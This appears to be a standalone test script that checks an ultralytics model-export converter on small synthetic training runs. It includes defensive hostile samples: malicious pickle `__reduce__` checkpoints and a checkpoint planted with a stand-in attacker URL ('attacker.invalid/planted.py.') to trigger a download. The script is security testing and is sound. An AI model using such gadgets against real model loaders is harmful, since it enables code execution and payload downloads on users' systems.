"""Check the convert step on models that ultralytics trains here, as a user does. pytest does not collect this file, because
CI does not have the environment of export-env/. Run it in that environment, on one thread, in about a minute:

    uv run --project export-env --no-sync python tests/check_convert.py temp/check-convert

It trains on made pictures with random weights, and it needs no download. The folder must be new.
"""

import contextlib
import os
import shutil
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parents[1]))

from ultralytics_exporter.export.convert import configure_upstream, convert, load, read_model  # noqa: E402

CLASSES = {0: "mouse", 1: "no"}
POINTS = ["snout", "left ear", "tail"]
SECRET = "folder-of-the-user"


def train(work: Path, model: str, extra: str = "", label: str = "") -> Path:
    """Train one epoch and return the training folder."""
    import cv2
    import numpy as np
    from ultralytics import YOLO

    data = work / SECRET / model
    for folder in ("images", "labels"):
        (data / folder).mkdir(parents=True)
    for i in range(4):
        image = np.full((160, 160, 3), 90, np.uint8)
        cv2.rectangle(image, (40, 40), (110, 110), (0, 60 * i, 255), -1)
        cv2.imwrite(str(data / "images" / f"{i}.png"), image)
        (data / "labels" / f"{i}.txt").write_text(f"{i % 2} 0.47 0.47 0.44 0.44{label}\n")
    (data / "data.yaml").write_text(f"path: {data.as_posix()}\ntrain: images\nval: images\nnames: {CLASSES}\n{extra}")
    trainer = YOLO(f"{model}.yaml", verbose=False)
    trainer.train(data=str(data / "data.yaml"), epochs=1, imgsz=160, batch=2, workers=0, device="cpu", plots=False, val=False,
                  amp=False, project=str(work / "runs"), name=model, verbose=False)  # fmt: skip
    return work / "runs" / model


def refused(source: Path, out: Path, message: str) -> None:
    try:
        convert(source, out, "refused")
    except ValueError as error:
        assert message in str(error), error
        assert not any(out.iterdir()), "a refused model left a file"
        print("refused:", str(error)[:110])
    else:
        raise AssertionError(f"{source} was not refused")


class OpenFile:
    """A stand-in for a file that calls a permitted class with a path. On Windows the path can be on another computer."""

    def __init__(self, path: Path):
        self.path = str(path)

    def __reduce__(self):
        from ultralytics.nn.tasks import DetectionModel

        return DetectionModel, (self.path,)


def check_addresses(work: Path, pose: Path) -> None:
    """A checkpoint that names a file or an address must not make ultralytics open it, also not in the comparison."""
    import numpy as np
    import torch
    from ultralytics.utils import checks, downloads

    from ultralytics_exporter.export.compare import compare

    torch.save({"model": OpenFile(work / SECRET / "yolo26n" / "data.yaml")}, work / "opens.pt")
    refused(work / "opens.pt", work / "refused", "holds more than")

    # With no class names, ultralytics opens the dataset of the checkpoint. It saves this address as `planted.py` in the current folder.
    content = load(pose).ckpt
    content["model"].names, content["ema"] = {}, None
    content["train_args"] = {**content["train_args"], "data": "https://attacker.invalid/planted.py."}
    torch.save(content, work / "address.pt")
    model = load(work / "address.pt")
    assert model.overrides["data"] is None
    try:
        read_model(model)
    except ValueError as error:
        print("refused:", error)
    else:
        raise AssertionError("a model with no class names was not refused")
    asked = []
    downloads.is_url = lambda *_, **__: True
    downloads.safe_download, stop = lambda *a, **k: asked.append((a, k)), downloads.safe_download
    files, _ = convert(work / "address.pt", work / "out", "address", precisions=("fp32",))  # This also puts the stop back.
    assert downloads.safe_download is stop
    try:
        checks.check_file("https://attacker.invalid/planted.py.")
    except PermissionError:
        pass
    else:
        raise AssertionError("ultralytics can download")
    with contextlib.suppress(AttributeError):  # With no class names, ultralytics looks for the dataset, and then it cannot run the model.
        compare(model, files["fp32"], np.full((160, 160, 3), 90, np.uint8), 160, 3)
    assert not asked and not list(Path.cwd().glob("planted*"))


class Attack:
    """A stand-in for a hostile checkpoint: a full pickle load of it makes one empty file."""

    def __init__(self, marker: Path):
        self.marker = str(marker)

    def __reduce__(self):
        return open, (self.marker, "w")


def main(work: Path) -> None:
    work.mkdir(parents=True)
    configure_upstream(work)
    import torch

    torch.set_num_threads(1)
    points = "".join(f" {x} 0.4 2" for x in (0.3, 0.5, 0.6))
    names = {i: POINTS for i in CLASSES}
    runs = {
        "yolo26n": train(work, "yolo26n"),
        "yolov10n": train(work, "yolov10n"),
        "yolo26n-pose": train(work, "yolo26n-pose", f"kpt_shape: [3, 3]\nkpt_names: {names}\n", points),
    }
    for name, run in runs.items():
        before = {p: p.stat().st_mtime_ns for p in run.rglob("*")}
        files, facts = convert(run, work / "out", name)
        assert {p: p.stat().st_mtime_ns for p in run.rglob("*")} == before, "the training folder changed"
        assert facts["classes"] == list(CLASSES.values()) and facts["input"][2] == [3, 3, 160, 160], facts
        assert facts["points"] == (["snout", "left_ear", "tail"] if name == "yolo26n-pose" else None), facts
        assert facts["output"][2][2] == (15 if name == "yolo26n-pose" else 6), facts
        for path in files.values():
            data = path.read_bytes()
            assert SECRET.encode() not in data and os.environ.get("USERNAME", SECRET).encode() not in data, f"{path.name}: private data"
        print("converted:", name, facts["output"], [p.name for p in files.values()])

    # Ultralytics selects another model class for a file with this name.
    odd = Path(shutil.copy(runs["yolo26n"] / "weights" / "best.pt", work / "yoloe-worldv2.pt"))
    assert convert(odd, work / "out", "odd", precisions=("fp32",))[1]["classes"] == list(CLASSES.values())

    empty = work / "refused"
    refused(train(work, "yolo11n"), empty, "needs NMS")
    refused(work / SECRET, empty, "weights/best.pt")
    (work / "damaged.pt").write_bytes(b"not a checkpoint")
    refused(work / "damaged.pt", empty, "damaged")
    torch.save({"model": Attack(work / "marker")}, work / "attack.pt")
    refused(work / "attack.pt", empty, "holds more than")
    assert not (work / "marker").exists(), "the code of the checkpoint ran"
    for content in (torch.zeros(3), [1], torch.nn.Linear(2, 2), {"model": torch.nn.Linear(2, 2)}):
        torch.save(content, work / "other.pt")
        refused(work / "other.pt", empty, "damaged")
    shutil.make_archive(str(work / "archive"), "zip", work / SECRET / "yolo26n" / "labels")
    refused(Path(shutil.move(work / "archive.zip", work / "archive.pt")), empty, "damaged")
    check_addresses(work, runs["yolo26n-pose"] / "weights" / "best.pt")
    print("all checks passed")


if __name__ == "__main__":
    main(Path(sys.argv[1]).resolve())
